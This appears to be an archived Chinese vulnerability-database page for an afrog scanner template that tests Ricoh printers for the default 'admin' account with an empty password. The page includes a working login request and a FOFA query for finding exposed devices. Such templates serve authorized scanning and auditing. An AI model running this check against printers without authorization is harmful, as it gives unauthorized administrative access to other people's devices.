---
title: 'ricoh-weak-password: Ricoh Weak Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ricoh
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/ricoh-weak-password.yaml
biupoc_url: https://poc.biu.life/ti/fsxpDHiPcmTXGklOQCD0PseK23yVxsm5NT1vKO4cLyviErIe2DaPFVU0qnAgOG6Pox3l50qaMg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ricoh/ricoh-weak-password.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.1
- https://www.ddosi.org/afrog/
- https://www.nccgroup.com/research/technical-advisory-multiple-vulnerabilities-in-ricoh-printers/
- https://www.ricoh.com/info/2023/0113_CVE-2022-43969
- https://www.vennercorp.com/blog/2014/07/13/what-is-the-default-ricoh-admin-passwords/
- https://community.spiceworks.com/t/how-do-i-reset-the-administrator-password-on-the-ricoh-aficio-mp-c2050/204373
---

# ricoh-weak-password: Ricoh Weak Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fsxpDHiPcmTXGklOQCD0PseK23yVxsm5NT1vKO4cLyviErIe2DaPFVU0qnAgOG6Pox3l50qaMg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ricoh
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ricoh printer weak password login.fofa: app="RICOH-打印机"

## PoC

```yaml
id: ricoh-weak-password

info:
  name: Ricoh Weak Password
  author: gy741
  severity: high
  verified: false
  description: |-
    Ricoh printer weak password login.
    fofa: app="RICOH-打印机"
  tags: ricoh,defaultpassword
  created: 2023/10/30

set:
  user1: "base64('admin')"
rules:
  r0:
    request:
      method: POST
      path: /web/guest/en/websys/webArch/login.cgi
      headers:
        Cookie: cookieOnOffChecker=on;
      body: wimToken=&userid_work=&userid={{user1}}&password_work=&password=&open=
    expression: response.status == 200 && 'wimsesid=[0-9]+'.bmatches(response.raw_header)
expression: r0()
```

独立文件：[`pocs/2025/2025_ricoh-weak-password-ricoh-weak-password.yaml`](../../pocs/2025/2025_ricoh-weak-password-ricoh-weak-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/ricoh-weak-password.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ricoh/ricoh-weak-password.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.1
- https://www.ddosi.org/afrog/
- https://www.nccgroup.com/research/technical-advisory-multiple-vulnerabilities-in-ricoh-printers/
- https://www.ricoh.com/info/2023/0113_CVE-2022-43969
- https://www.vennercorp.com/blog/2014/07/13/what-is-the-default-ricoh-admin-passwords/
- https://community.spiceworks.com/t/how-do-i-reset-the-administrator-password-on-the-ricoh-aficio-mp-c2050/204373
